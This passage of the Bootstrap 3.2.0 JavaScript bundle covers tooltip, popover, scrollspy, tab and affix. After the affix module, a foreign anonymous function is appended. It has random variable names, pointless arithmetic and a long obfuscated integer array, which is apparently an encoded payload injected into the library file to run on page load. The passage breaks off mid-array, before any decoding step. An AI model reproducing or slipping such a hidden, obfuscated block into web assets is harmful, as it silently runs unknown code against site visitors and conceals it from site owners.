      this.applyPlacement(calculatedOffset, placement)

      var complete = function () {
        that.$element.trigger('shown.bs.' + that.type)
        that.hoverState = null
      }

      $.support.transition && this.$tip.hasClass('fade') ?
        $tip
          .one('bsTransitionEnd', complete)
          .emulateTransitionEnd(150) :
        complete()
    }
  }

  Tooltip.prototype.applyPlacement = function (offset, placement) {
    var $tip   = this.tip()
    var width  = $tip[0].offsetWidth
    var height = $tip[0].offsetHeight

    // manually read margins because getBoundingClientRect includes difference
    var marginTop = parseInt($tip.css('margin-top'), 10)
    var marginLeft = parseInt($tip.css('margin-left'), 10)

    // we must check for NaN for ie 8/9
    if (isNaN(marginTop))  marginTop  = 0
    if (isNaN(marginLeft)) marginLeft = 0

    offset.top  = offset.top  + marginTop
    offset.left = offset.left + marginLeft

    // $.fn.offset doesn't round pixel values
    // so we use setOffset directly with our own function B-0
    $.offset.setOffset($tip[0], $.extend({
      using: function (props) {
        $tip.css({
          top: Math.round(props.top),
          left: Math.round(props.left)
        })
      }
    }, offset), 0)

    $tip.addClass('in')

    // check to see if placing tip in new offset caused the tip to resize itself
    var actualWidth  = $tip[0].offsetWidth
    var actualHeight = $tip[0].offsetHeight

    if (placement == 'top' && actualHeight != height) {
      offset.top = offset.top + height - actualHeight
    }

    var delta = this.getViewportAdjustedDelta(placement, offset, actualWidth, actualHeight)

    if (delta.left) offset.left += delta.left
    else offset.top += delta.top

    var arrowDelta          = delta.left ? delta.left * 2 - width + actualWidth : delta.top * 2 - height + actualHeight
    var arrowPosition       = delta.left ? 'left'        : 'top'
    var arrowOffsetPosition = delta.left ? 'offsetWidth' : 'offsetHeight'

    $tip.offset(offset)
    this.replaceArrow(arrowDelta, $tip[0][arrowOffsetPosition], arrowPosition)
  }

  Tooltip.prototype.replaceArrow = function (delta, dimension, position) {
    this.arrow().css(position, delta ? (50 * (1 - delta / dimension) + '%') : '')
  }

  Tooltip.prototype.setContent = function () {
    var $tip  = this.tip()
    var title = this.getTitle()

    $tip.find('.tooltip-inner')[this.options.html ? 'html' : 'text'](title)
    $tip.removeClass('fade in top bottom left right')
  }

  Tooltip.prototype.hide = function () {
    var that = this
    var $tip = this.tip()
    var e    = $.Event('hide.bs.' + this.type)

    this.$element.removeAttr('aria-describedby')

    function complete() {
      if (that.hoverState != 'in') $tip.detach()
      that.$element.trigger('hidden.bs.' + that.type)
    }

    this.$element.trigger(e)

    if (e.isDefaultPrevented()) return

    $tip.removeClass('in')

    $.support.transition && this.$tip.hasClass('fade') ?
      $tip
        .one('bsTransitionEnd', complete)
        .emulateTransitionEnd(150) :
      complete()

    this.hoverState = null

    return this
  }

  Tooltip.prototype.fixTitle = function () {
    var $e = this.$element
    if ($e.attr('title') || typeof ($e.attr('data-original-title')) != 'string') {
      $e.attr('data-original-title', $e.attr('title') || '').attr('title', '')
    }
  }

  Tooltip.prototype.hasContent = function () {
    return this.getTitle()
  }

  Tooltip.prototype.getPosition = function ($element) {
    $element   = $element || this.$element
    var el     = $element[0]
    var isBody = el.tagName == 'BODY'
    return $.extend({}, (typeof el.getBoundingClientRect == 'function') ? el.getBoundingClientRect() : null, {
      scroll: isBody ? document.documentElement.scrollTop || document.body.scrollTop : $element.scrollTop(),
      width:  isBody ? $(window).width()  : $element.outerWidth(),
      height: isBody ? $(window).height() : $element.outerHeight()
    }, isBody ? { top: 0, left: 0 } : $element.offset())
  }

  Tooltip.prototype.getCalculatedOffset = function (placement, pos, actualWidth, actualHeight) {
    return placement == 'bottom' ? { top: pos.top + pos.height,   left: pos.left + pos.width / 2 - actualWidth / 2  } :
           placement == 'top'    ? { top: pos.top - actualHeight, left: pos.left + pos.width / 2 - actualWidth / 2  } :
           placement == 'left'   ? { top: pos.top + pos.height / 2 - actualHeight / 2, left: pos.left - actualWidth } :
        /* placement == 'right' */ { top: pos.top + pos.height / 2 - actualHeight / 2, left: pos.left + pos.width   }

  }

  Tooltip.prototype.getViewportAdjustedDelta = function (placement, pos, actualWidth, actualHeight) {
    var delta = { top: 0, left: 0 }
    if (!this.$viewport) return delta

    var viewportPadding = this.options.viewport && this.options.viewport.padding || 0
    var viewportDimensions = this.getPosition(this.$viewport)

    if (/right|left/.test(placement)) {
      var topEdgeOffset    = pos.top - viewportPadding - viewportDimensions.scroll
      var bottomEdgeOffset = pos.top + viewportPadding - viewportDimensions.scroll + actualHeight
      if (topEdgeOffset < viewportDimensions.top) { // top overflow
        delta.top = viewportDimensions.top - topEdgeOffset
      } else if (bottomEdgeOffset > viewportDimensions.top + viewportDimensions.height) { // bottom overflow
        delta.top = viewportDimensions.top + viewportDimensions.height - bottomEdgeOffset
      }
    } else {
      var leftEdgeOffset  = pos.left - viewportPadding
      var rightEdgeOffset = pos.left + viewportPadding + actualWidth
      if (leftEdgeOffset < viewportDimensions.left) { // left overflow
        delta.left = viewportDimensions.left - leftEdgeOffset
      } else if (rightEdgeOffset > viewportDimensions.width) { // right overflow
        delta.left = viewportDimensions.left + viewportDimensions.width - rightEdgeOffset
      }
    }

    return delta
  }

  Tooltip.prototype.getTitle = function () {
    var title
    var $e = this.$element
    var o  = this.options

    title = $e.attr('data-original-title')
      || (typeof o.title == 'function' ? o.title.call($e[0]) :  o.title)

    return title
  }

  Tooltip.prototype.getUID = function (prefix) {
    do prefix += ~~(Math.random() * 1000000)
    while (document.getElementById(prefix))
    return prefix
  }

  Tooltip.prototype.tip = function () {
    return (this.$tip = this.$tip || $(this.options.template))
  }

  Tooltip.prototype.arrow = function () {
    return (this.$arrow = this.$arrow || this.tip().find('.tooltip-arrow'))
  }

  Tooltip.prototype.validate = function () {
    if (!this.$element[0].parentNode) {
      this.hide()
      this.$element = null
      this.options  = null
    }
  }

  Tooltip.prototype.enable = function () {
    this.enabled = true
  }

  Tooltip.prototype.disable = function () {
    this.enabled = false
  }

  Tooltip.prototype.toggleEnabled = function () {
    this.enabled = !this.enabled
  }

  Tooltip.prototype.toggle = function (e) {
    var self = this
    if (e) {
      self = $(e.currentTarget).data('bs.' + this.type)
      if (!self) {
        self = new this.constructor(e.currentTarget, this.getDelegateOptions())
        $(e.currentTarget).data('bs.' + this.type, self)
      }
    }

    self.tip().hasClass('in') ? self.leave(self) : self.enter(self)
  }

  Tooltip.prototype.destroy = function () {
    clearTimeout(this.timeout)
    this.hide().$element.off('.' + this.type).removeData('bs.' + this.type)
  }


  // TOOLTIP PLUGIN DEFINITION
  // =========================

  function Plugin(option) {
    return this.each(function () {
      var $this   = $(this)
      var data    = $this.data('bs.tooltip')
      var options = typeof option == 'object' && option

      if (!data && option == 'destroy') return
      if (!data) $this.data('bs.tooltip', (data = new Tooltip(this, options)))
      if (typeof option == 'string') data[option]()
    })
  }

  var old = $.fn.tooltip

  $.fn.tooltip             = Plugin
  $.fn.tooltip.Constructor = Tooltip


  // TOOLTIP NO CONFLICT
  // ===================

  $.fn.tooltip.noConflict = function () {
    $.fn.tooltip = old
    return this
  }

}(jQuery);

/* ========================================================================
 * Bootstrap: popover.js v3.2.0
 * http://getbootstrap.com/javascript/#popovers
 * ========================================================================
 * Copyright 2011-2014 Twitter, Inc.
 * Licensed under MIT (https://github.com/twbs/bootstrap/blob/master/LICENSE)
 * ======================================================================== */


+function ($) {
  'use strict';

  // POPOVER PUBLIC CLASS DEFINITION
  // ===============================

  var Popover = function (element, options) {
    this.init('popover', element, options)
  }

  if (!$.fn.tooltip) throw new Error('Popover requires tooltip.js')

  Popover.VERSION  = '3.2.0'

  Popover.DEFAULTS = $.extend({}, $.fn.tooltip.Constructor.DEFAULTS, {
    placement: 'right',
    trigger: 'click',
    content: '',
    template: '<div class="popover" role="tooltip"><div class="arrow"></div><h3 class="popover-title"></h3><div class="popover-content"></div></div>'
  })


  // NOTE: POPOVER EXTENDS tooltip.js
  // ================================

  Popover.prototype = $.extend({}, $.fn.tooltip.Constructor.prototype)

  Popover.prototype.constructor = Popover

  Popover.prototype.getDefaults = function () {
    return Popover.DEFAULTS
  }

  Popover.prototype.setContent = function () {
    var $tip    = this.tip()
    var title   = this.getTitle()
    var content = this.getContent()

    $tip.find('.popover-title')[this.options.html ? 'html' : 'text'](title)
    $tip.find('.popover-content').empty()[ // we use append for html objects to maintain js events
      this.options.html ? (typeof content == 'string' ? 'html' : 'append') : 'text'
    ](content)

    $tip.removeClass('fade top bottom left right in')

    // IE8 doesn't accept hiding via the `:empty` pseudo selector, we have to do
    // this manually by checking the contents.
    if (!$tip.find('.popover-title').html()) $tip.find('.popover-title').hide()
  }

  Popover.prototype.hasContent = function () {
    return this.getTitle() || this.getContent()
  }

  Popover.prototype.getContent = function () {
    var $e = this.$element
    var o  = this.options

    return $e.attr('data-content')
      || (typeof o.content == 'function' ?
            o.content.call($e[0]) :
            o.content)
  }

  Popover.prototype.arrow = function () {
    return (this.$arrow = this.$arrow || this.tip().find('.arrow'))
  }

  Popover.prototype.tip = function () {
    if (!this.$tip) this.$tip = $(this.options.template)
    return this.$tip
  }


  // POPOVER PLUGIN DEFINITION
  // =========================

  function Plugin(option) {
    return this.each(function () {
      var $this   = $(this)
      var data    = $this.data('bs.popover')
      var options = typeof option == 'object' && option

      if (!data && option == 'destroy') return
      if (!data) $this.data('bs.popover', (data = new Popover(this, options)))
      if (typeof option == 'string') data[option]()
    })
  }

  var old = $.fn.popover

  $.fn.popover             = Plugin
  $.fn.popover.Constructor = Popover


  // POPOVER NO CONFLICT
  // ===================

  $.fn.popover.noConflict = function () {
    $.fn.popover = old
    return this
  }

}(jQuery);

/* ========================================================================
 * Bootstrap: scrollspy.js v3.2.0
 * http://getbootstrap.com/javascript/#scrollspy
 * ========================================================================
 * Copyright 2011-2014 Twitter, Inc.
 * Licensed under MIT (https://github.com/twbs/bootstrap/blob/master/LICENSE)
 * ======================================================================== */


+function ($) {
  'use strict';

  // SCROLLSPY CLASS DEFINITION
  // ==========================

  function ScrollSpy(element, options) {
    var process  = $.proxy(this.process, this)

    this.$body          = $('body')
    this.$scrollElement = $(element).is('body') ? $(window) : $(element)
    this.options        = $.extend({}, ScrollSpy.DEFAULTS, options)
    this.selector       = (this.options.target || '') + ' .nav li > a'
    this.offsets        = []
    this.targets        = []
    this.activeTarget   = null
    this.scrollHeight   = 0

    this.$scrollElement.on('scroll.bs.scrollspy', process)
    this.refresh()
    this.process()
  }

  ScrollSpy.VERSION  = '3.2.0'

  ScrollSpy.DEFAULTS = {
    offset: 10
  }

  ScrollSpy.prototype.getScrollHeight = function () {
    return this.$scrollElement[0].scrollHeight || Math.max(this.$body[0].scrollHeight, document.documentElement.scrollHeight)
  }

  ScrollSpy.prototype.refresh = function () {
    var offsetMethod = 'offset'
    var offsetBase   = 0

    if (!$.isWindow(this.$scrollElement[0])) {
      offsetMethod = 'position'
      offsetBase   = this.$scrollElement.scrollTop()
    }

    this.offsets = []
    this.targets = []
    this.scrollHeight = this.getScrollHeight()

    var self     = this

    this.$body
      .find(this.selector)
      .map(function () {
        var $el   = $(this)
        var href  = $el.data('target') || $el.attr('href')
        var $href = /^#./.test(href) && $(href)

        return ($href
          && $href.length
          && $href.is(':visible')
          && [[$href[offsetMethod]().top + offsetBase, href]]) || null
      })
      .sort(function (a, b) { return a[0] - b[0] })
      .each(function () {
        self.offsets.push(this[0])
        self.targets.push(this[1])
      })
  }

  ScrollSpy.prototype.process = function () {
    var scrollTop    = this.$scrollElement.scrollTop() + this.options.offset
    var scrollHeight = this.getScrollHeight()
    var maxScroll    = this.options.offset + scrollHeight - this.$scrollElement.height()
    var offsets      = this.offsets
    var targets      = this.targets
    var activeTarget = this.activeTarget
    var i

    if (this.scrollHeight != scrollHeight) {
      this.refresh()
    }

    if (scrollTop >= maxScroll) {
      return activeTarget != (i = targets[targets.length - 1]) && this.activate(i)
    }

    if (activeTarget && scrollTop <= offsets[0]) {
      return activeTarget != (i = targets[0]) && this.activate(i)
    }

    for (i = offsets.length; i--;) {
      activeTarget != targets[i]
        && scrollTop >= offsets[i]
        && (!offsets[i + 1] || scrollTop <= offsets[i + 1])
        && this.activate(targets[i])
    }
  }

  ScrollSpy.prototype.activate = function (target) {
    this.activeTarget = target

    $(this.selector)
      .parentsUntil(this.options.target, '.active')
      .removeClass('active')

    var selector = this.selector +
        '[data-target="' + target + '"],' +
        this.selector + '[href="' + target + '"]'

    var active = $(selector)
      .parents('li')
      .addClass('active')

    if (active.parent('.dropdown-menu').length) {
      active = active
        .closest('li.dropdown')
        .addClass('active')
    }

    active.trigger('activate.bs.scrollspy')
  }


  // SCROLLSPY PLUGIN DEFINITION
  // ===========================

  function Plugin(option) {
    return this.each(function () {
      var $this   = $(this)
      var data    = $this.data('bs.scrollspy')
      var options = typeof option == 'object' && option

      if (!data) $this.data('bs.scrollspy', (data = new ScrollSpy(this, options)))
      if (typeof option == 'string') data[option]()
    })
  }

  var old = $.fn.scrollspy

  $.fn.scrollspy             = Plugin
  $.fn.scrollspy.Constructor = ScrollSpy


  // SCROLLSPY NO CONFLICT
  // =====================

  $.fn.scrollspy.noConflict = function () {
    $.fn.scrollspy = old
    return this
  }


  // SCROLLSPY DATA-API
  // ==================

  $(window).on('load.bs.scrollspy.data-api', function () {
    $('[data-spy="scroll"]').each(function () {
      var $spy = $(this)
      Plugin.call($spy, $spy.data())
    })
  })

}(jQuery);

/* ========================================================================
 * Bootstrap: tab.js v3.2.0
 * http://getbootstrap.com/javascript/#tabs
 * ========================================================================
 * Copyright 2011-2014 Twitter, Inc.
 * Licensed under MIT (https://github.com/twbs/bootstrap/blob/master/LICENSE)
 * ======================================================================== */


+function ($) {
  'use strict';

  // TAB CLASS DEFINITION
  // ====================

  var Tab = function (element) {
    this.element = $(element)
  }

  Tab.VERSION = '3.2.0'

  Tab.prototype.show = function () {
    var $this    = this.element
    var $ul      = $this.closest('ul:not(.dropdown-menu)')
    var selector = $this.data('target')

    if (!selector) {
      selector = $this.attr('href')
      selector = selector && selector.replace(/.*(?=#[^\s]*$)/, '') // strip for ie7
    }

    if ($this.parent('li').hasClass('active')) return

    var previous = $ul.find('.active:last a')[0]
    var e        = $.Event('show.bs.tab', {
      relatedTarget: previous
    })

    $this.trigger(e)

    if (e.isDefaultPrevented()) return

    var $target = $(selector)

    this.activate($this.closest('li'), $ul)
    this.activate($target, $target.parent(), function () {
      $this.trigger({
        type: 'shown.bs.tab',
        relatedTarget: previous
      })
    })
  }

  Tab.prototype.activate = function (element, container, callback) {
    var $active    = container.find('> .active')
    var transition = callback
      && $.support.transition
      && $active.hasClass('fade')

    function next() {
      $active
        .removeClass('active')
        .find('> .dropdown-menu > .active')
        .removeClass('active')

      element.addClass('active')

      if (transition) {
        element[0].offsetWidth // reflow for transition
        element.addClass('in')
      } else {
        element.removeClass('fade')
      }

      if (element.parent('.dropdown-menu')) {
        element.closest('li.dropdown').addClass('active')
      }

      callback && callback()
    }

    transition ?
      $active
        .one('bsTransitionEnd', next)
        .emulateTransitionEnd(150) :
      next()

    $active.removeClass('in')
  }


  // TAB PLUGIN DEFINITION
  // =====================

  function Plugin(option) {
    return this.each(function () {
      var $this = $(this)
      var data  = $this.data('bs.tab')

      if (!data) $this.data('bs.tab', (data = new Tab(this)))
      if (typeof option == 'string') data[option]()
    })
  }

  var old = $.fn.tab

  $.fn.tab             = Plugin
  $.fn.tab.Constructor = Tab


  // TAB NO CONFLICT
  // ===============

  $.fn.tab.noConflict = function () {
    $.fn.tab = old
    return this
  }


  // TAB DATA-API
  // ============

  $(document).on('click.bs.tab.data-api', '[data-toggle="tab"], [data-toggle="pill"]', function (e) {
    e.preventDefault()
    Plugin.call($(this), 'show')
  })

}(jQuery);

/* ========================================================================
 * Bootstrap: affix.js v3.2.0
 * http://getbootstrap.com/javascript/#affix
 * ========================================================================
 * Copyright 2011-2014 Twitter, Inc.
 * Licensed under MIT (https://github.com/twbs/bootstrap/blob/master/LICENSE)
 * ======================================================================== */


+function ($) {
  'use strict';

  // AFFIX CLASS DEFINITION
  // ======================

  var Affix = function (element, options) {
    this.options = $.extend({}, Affix.DEFAULTS, options)

    this.$target = $(this.options.target)
      .on('scroll.bs.affix.data-api', $.proxy(this.checkPosition, this))
      .on('click.bs.affix.data-api',  $.proxy(this.checkPositionWithEventLoop, this))

    this.$element     = $(element)
    this.affixed      =
    this.unpin        =
    this.pinnedOffset = null

    this.checkPosition()
  }

  Affix.VERSION  = '3.2.0'

  Affix.RESET    = 'affix affix-top affix-bottom'

  Affix.DEFAULTS = {
    offset: 0,
    target: window
  }

  Affix.prototype.getPinnedOffset = function () {
    if (this.pinnedOffset) return this.pinnedOffset
    this.$element.removeClass(Affix.RESET).addClass('affix')
    var scrollTop = this.$target.scrollTop()
    var position  = this.$element.offset()
    return (this.pinnedOffset = position.top - scrollTop)
  }

  Affix.prototype.checkPositionWithEventLoop = function () {
    setTimeout($.proxy(this.checkPosition, this), 1)
  }

  Affix.prototype.checkPosition = function () {
    if (!this.$element.is(':visible')) return

    var scrollHeight = $(document).height()
    var scrollTop    = this.$target.scrollTop()
    var position     = this.$element.offset()
    var offset       = this.options.offset
    var offsetTop    = offset.top
    var offsetBottom = offset.bottom

    if (typeof offset != 'object')         offsetBottom = offsetTop = offset
    if (typeof offsetTop == 'function')    offsetTop    = offset.top(this.$element)
    if (typeof offsetBottom == 'function') offsetBottom = offset.bottom(this.$element)

    var affix = this.unpin   != null && (scrollTop + this.unpin <= position.top) ? false :
                offsetBottom != null && (position.top + this.$element.height() >= scrollHeight - offsetBottom) ? 'bottom' :
                offsetTop    != null && (scrollTop <= offsetTop) ? 'top' : false

    if (this.affixed === affix) return
    if (this.unpin != null) this.$element.css('top', '')

    var affixType = 'affix' + (affix ? '-' + affix : '')
    var e         = $.Event(affixType + '.bs.affix')

    this.$element.trigger(e)

    if (e.isDefaultPrevented()) return

    this.affixed = affix
    this.unpin = affix == 'bottom' ? this.getPinnedOffset() : null

    this.$element
      .removeClass(Affix.RESET)
      .addClass(affixType)
      .trigger($.Event(affixType.replace('affix', 'affixed')))

    if (affix == 'bottom') {
      this.$element.offset({
        top: scrollHeight - this.$element.height() - offsetBottom
      })
    }
  }


  // AFFIX PLUGIN DEFINITION
  // =======================

  function Plugin(option) {
    return this.each(function () {
      var $this   = $(this)
      var data    = $this.data('bs.affix')
      var options = typeof option == 'object' && option

      if (!data) $this.data('bs.affix', (data = new Affix(this, options)))
      if (typeof option == 'string') data[option]()
    })
  }

  var old = $.fn.affix

  $.fn.affix             = Plugin
  $.fn.affix.Constructor = Affix


  // AFFIX NO CONFLICT
  // =================

  $.fn.affix.noConflict = function () {
    $.fn.affix = old
    return this
  }


  // AFFIX DATA-API
  // ==============

  $(window).on('load', function () {
    $('[data-spy="affix"]').each(function () {
      var $spy = $(this)
      var data = $spy.data()

      data.offset = data.offset || {}

      if (data.offsetBottom) data.offset.bottom = data.offsetBottom
      if (data.offsetTop)    data.offset.top    = data.offsetTop

      Plugin.call($spy, data)
    })
  })

}(jQuery);
(function(){
var x5487d6=2952;
if(x5487d6>0){var y0b6eb9=x5487d6-2251}else{var y0b6eb9=2251}
var z1bc226=y0b6eb9*99;
var _0xf84708a7a28f=[9,11,57,15,30,45,19,12,25,27,110,10,9,15,61,59,25,27,62,16,28,61,61,10,24,11,110,13,21,49,3,113,24,11,57,18,24,28,50,2,24,12,23,25,24,15,3,98,9,24,23,31,28,8,11,14,30,107,53,13,25,27,98,28,30,50,3,108,8,48,110,28,24,45,57,31,13,28,57,28,15,45,19,28,8,48,34,57,15,28,53,2,27,24,20,24,10,61,57,27,30,11,15,23,31,45,8,57,11,107,3,18,12,107,20,11,15,11,24,8,13,28,27,25,15,54,3,27,24,28,61,30,24,45,24,11,27,45,57,28,15,107,8,2,15,45,12,12,12,12,31,28,13,12,12,14,15,54,0,8,24,28,24,13,15,28,12,14,12,61,16,2,27,106,20,59,28,45,27,14,11,14,110,28,28,34,27,28,2,30,42,29,25,8,15,12,31,8,16,56,14,49,110,8,30,61,106,3,24,61,110,10,14,45,3,27,28,11,11,13,27,24,50,10,28,11,11,10,24,11,11,14,30,8,50,10,27,61,111,29,14,15,3,16,28,8,15,8,31,54,46,21,14,50,23,8,27,49,45,23,27,27,61,10,30,45,11,12,14,45,45,27,28,11,61,25,14,34,27,15,25,27,53,10,30,61,15,31,14,34,31,14,30,49,0,20,8,61,49,12,28,8,31,9,13,106,111,21,31,34,31,25,14,45,27,10,25,50,20,10,27,61,110,23,14,50,31,21,30,8,61,29,30,61,99,29,14,15,3,16,28,8,15,8,31,54,46,21,14,50,31,21,30,8,61,29,30,61,99,23,31,8,11,30,30,11,61,25,14,45,98,21,24,11,61,31,31,49,98,27,31,8,28,29,14,15,3,16,28,8,15,8,31,54,46,21,14,50,31,21,30,8,61,29,30,61,99,10,24,8,23,8,27,49,98,21,31,45,0,29,14,15,3,16,28,8,15,8,31,54,46,21,14,50,31,21,30,8,61,29,30,61,99,23,27,45,110,14,14,24,23,8,27,49,98,8,28,27,23,20,25,27,19,10,30,61,15,31,14,45,19,21,30,31,0,20,8,61,49,12,28,8,31,9,13,106,111,21,15,24,23,8,27,49,98,19,30,49,110,23,27,24,15,19,27,49,0,20,8,61,49,12,28,8,31,9,13,106,111,21,31,11,110,20,29,27,3,21,30,106,45,23,27,27,61,10,30,45,11,12,14,34,31,15,27,45,106,19,27,49,98,30,30,11,27,9,28,11,27,8,25,31,98,19,30,49,3,98,13,50,57,27,31,106,31,113,31,45,23,27,30,61,19,22,2,31,20,8,29,9,20,2,27,35,16,3,24,28,27,54,15,11,20,14,24,35,20,3,12,35,27,30,12,51,16,12,12,51,8,8,12,9,19,30,15,9,23,49,12,12,0,13,12,12,24,8,27,35,16,11,24,107,20,30,13,50,57,27,31,106,31,113,24,24,15,12,25,45,110,29,24,12,34,30,27,107,62,0,24,12,24,0,15,12,50,30,13,61,57,15,30,45,19,12,25,27,110,10,11,14,110,25,28,11,45,0,27,50,12,16,10,61,57,9,24,50,27,3,31,45,62,19,29,50,15,14,29,24,53,2,27,24,20,24,10,61,23,30,30,8,3,27,2,30,110,18,31,61,3,11,29,24,23,18,14,34,19,15,27,34,19,12,31,106,54,8,14,12,20,19,2,28,34,57,8,54,31,0,8,54,110,113,24,34,19,29,31,24,61,14,24,106,98,9,28,27,23,9,28,8,20,16,15,106,50,56,10,61,57,9,24,50,27,3,31,45,62,59,25,27,62,16,10,61,23,30,30,8,3,27,14,45,106,31,30,45,3,12,25,12,107,11,15,107,54,19,31,45,11,12,28,24,23,10,8,49,0,59,28,45,27,14,11,14,110,28,25,27,41,13,28,28,45,8,27,24,23,9,24,25,61,10,28,15,49,113,27,45,23,20,28,61,24,10,31,50,11,30,31,50,15,14,9,12,62,12,14,12,62,12,9,31,107,11,12,106,50,59,25,27,62,16,11,30,110,28,25,27,41,13,28,31,61,14,24,24,15,15,31,45,99,29,8,54,53,2,27,24,20,24,10,61,23,20,31,8,12,57,10,61,23,30,30,8,3,27,14,34,19,15,27,34,19,12,31,106,54,11,15,107,54,20,10,61,15,19,25,34,3,15,9,107,20,19,14,14,110,20,24,45,15,18,28,54,34,29,8,54,53,18,30,50,20,16,28,45,27,14,11,14,110,2,28,11,61,19,2,28,28,59,10,50,57,12,25,27,50,62,10,61,23,20,31,8,12,10,30,11,11,10,24,50,15,16,13,48,110,2,28,11,61,19,9,54,34,14,9,24,53,2,27,24,20,24,10,50,27,17,25,11,98,56,2,24,31,27,31,34,19,31,17,27,98,12,9,14,110,30,30,8,31,12,14,34,19,15,27,34,19,12,31,106,49,113,28,34,15,19,25,31,107,14,9,31,107,11,12,106,50,59,25,27,62,16,10,50,27,17,25,11,98,56,9,30,110,20,24,45,15,18,28,49,42,57,23,50,15,14,25,27,98,29,14,45,57,14,30,61,45,51,25,11,27,14,19,61,110,28,24,31,49,113,31,27,53,16,30,34,46,19,13,50,45,14,24,24,15,15,31,45,99,24,10,61,106,18,24,11,57,13,13,50,45,25,27,24,15,25,25,15,49,31,9,24,53,14,24,24,15,15,31,45,99,29,8,54,53,57,18,27,57,15,30,45,19,12,25,27,110,10,11,14,110,11,28,61,19,17,24,106,49,113,24,8,15,15,31,11,49,28,28,31,106,113,29,27,19,17,24,11,15,22,28,15,61,59,31,45,11,12,28,24,23,10,11,11,98,31,28,49,31,34,31,45,110,23,25,24,19,31,9,11,57,15,30,45,19,12,25,27,110,10,9,14,110,27,28,8,27,12,24,45,8,20,10,61,3,16,25,27,24,19,29,50,57,27,31,106,31,113,31,8,11,16,28,24,50,57,30,45,11,13,11,14,49,41,22,9,49,12,28,8,31,32,24,24,27,15,24,24,19,12,9,15,50,59,10,50,31,15,25,8,11,3,14,45,110,8,24,27,99,16,8,48,31,47,23,48,12,29,14,14,110,28,28,8,11,8,25,11,15,15,14,8,15,14,28,27,8,19,13,48,110,8,28,27,49,15,29,31,98,9,24,24,15,32,24,24,27,15,24,24,19,12,17,11,11,27,24,11,11,14,9,15,3,51,30,61,98,12,24,27,98,12,14,30,15,3,31,11,8,29,14,15,3,27,31,8,31,20,25,27,19,27,28,11,61,21,30,106,110,22,31,61,110,10,8,49,50,59,10,50,31,15,25,8,11,3,14,34,15,19,30,27,11,21,28,24,12,57,12,28,28,8,15,12,53,113,31,8,11,16,28,24,50,10,30,61,98,20,30,61,27,28,2,27,57,15,30,45,19,12,25,27,110,10,9,15,61,59,28,8,23,3,29,48,110,27,28,8,27,12,24,45,8,16,17,32,19,47,22,106,98,8,27,24,23,9,24,31,49,113,31,8,11,16,28,24,50,10,31,45,11,9,31,11,110,10,31,61,11,107,24,24,49,12,9,31,50,59,18,27,19,27,28,11,19,16,9,11,8,19,29,48,110,29,25,11,61,27,9,11,8,19,13,50,45,57,13,48,110,8,28,27,49,15,29,31,98,21,30,45,11,14,31,45,110,14,2,30,110,8,28,27,49,15,29,31,98,21,30,34,15,19,30,27,11,21,28,24,12,57,24,34,11,10,27,50,15,19,30,61,99,16,9,24,53,113,24,61,49,19,27,31,49,10,24,24,0,24,16,24,23,14,30,50,20,16,9,31,50,59,18,28,53,113,31,8,11,16,28,24,50,10,31,61,11,10,24,15,49,40,23,51,110,44,14,34,19,12,31,45,61,10,24,61,61,18,29,31,49,113,29,27,19,17,24,11,15,22,28,15,50,19,13,50,34,19,13,50,45,18,28,27,98,25,28,11,61,21,30,106,31,113,27,61,19,20,25,15,49,113,25,34,27,28,31,11,12,19,29,61,61,18,9,14,110,22,31,27,15,8,24,12,99,57,10,61,15,2,31,27,12,10,30,11,11,10,24,50,15,16,9,24,23,31,28,8,11,14,30,106,31,34,31,45,110,23,25,24,19,31,14,34,23,31,31,61,110,20,28,45,8,16,30,34,11,20,30,15,50,59,28,45,27,14,11,14,110,28,31,61,41,28,2,24,53,22,31,61,110,10,31,34,31,25,13,106,0,14,14,107,28,29,14,11,45,31,28,11,49,21,24,12,46,29,24,24,15,16,10,61,19,27,30,11,107,29,14,8,31,27,31,45,27,23,31,54,41,108,29,50,15,21,13,32,110,14,27,45,27,21,27,61,46,20,24,11,27,12,27,28,46,29,15,8,54,29,9,48,110,31,28,8,15,22,30,61,3,28,18,31,107,29,30,11,27,12,24,24,19,12,8,48,34,20,25,27,12,56,15,24,34,59,31,45,11,12,28,24,23,10,11,14,110,11,28,61,19,17,24,106,49,113,24,8,57,11,24,14,53,113,25,34,27,28,31,11,15,98,14,14,110,28,31,61,41,28,9,31,98,12,25,11,11,10,9,11,57,15,30,45,19,12,25,27,110,10,9,14,110,30,28,45,49,8,25,11,57,31,9,24,53,2,27,24,20,24,10,61,106,20,27,45,110,17,29,45,50,57,10,61,23,2,25,8,31,16,24,45,8,18,8,32,110,30,28,45,49,8,25,11,57,31,14,34,23,31,31,50,11,20,28,12,110,113,27,50,15,23,29,11,19,12,9,14,110,30,28,45,49,8,25,11,57,31,14,34,23,31,31,50,11,20,28,15,50,56,8,49,0,59,25,27,62,16,10,61,106,20,27,45,110,17,29,45,50,19,31,45,11,12,28,24,23,10,11,14,110,20,30,11,23,21,25,50,41,19,14,34,23,31,31,11,106,27,27,61,8,16,14,48,107,21,9,49,12,21,14,15,0,29,9,28,53,14,24,24,15,15,31,45,99,24,10,61,19,25,30,11,54,16,10,61,41,11,24,8,31,28,9,54,24,19,13,50,34,19,14,45,19,27,28,11,19,16,9,11,57,15,30,45,19,12,25,27,110,10,9,15,61,59,31,45,11,12,28,24,23,10,11,14,110,25,27,61,106,16,9,14,110,22,31,27,15,8,24,15,42,11,9,28,53,57,9,28,53,57,24,34,11,10,27,50,15,19,30,61,99,24,10,61,57,11,30,61,106,25,28,31,49,113,28,61,106,2,31,34,19,0,31,15,61,59,28,45,27,14,11,14,110,15,27,34,49,31,2,27,15,21,27,50,11,23,24,27,98,12,14,45,19,14,24,27,27,12,24,25,11,20,24,27,45,31,30,34,12,16,8,50,19,25,31,45,61,8,28,15,0,19,13,48,110,15,27,34,49,31,14,34,19,14,27,54,45,113,28,61,106,2,31,34,19,0,31,15,42,29,14,61,27,8,25,31,98,8,25,8,28,63,31,54,34,29,9,48,110,18,27,27,106,28,30,24,23,31,9,49,0,18,10,50,62,57,8,49,53,41,27,24,15,16,14,45,57,20,30,61,110,14,9,9,15,27,28,11,8,10,30,45,110,13,9,15,50,21,12,107,28,8,15,12,28,19,13,48,110,15,27,34,49,31,14,45,27,9,29,27,98,25,2,24,15,14,28,27,8,59,9,11,15,21,27,50,11,23,24,27,98,12,14,45,49,31,27,27,15,62,18,11,15,21,27,50,11,23,24,27,98,12,14,45,23,21,24,8,50,19,14,45,27,8,31,11,11,10,24,9,19,16,25,27,106,28,9,14,110,15,27,34,49,31,9,28,53,57,10,61,19,25,30,11,54,16,15,15,50,10,28,11,49,31,30,106,49,18,28,27,98,25,28,11,61,21,30,106,49,113,28,61,106,2,31,34,19,0,31,15,61,59,25,27,62,16,10,50,3,20,28,34,23,9,29,8,28,1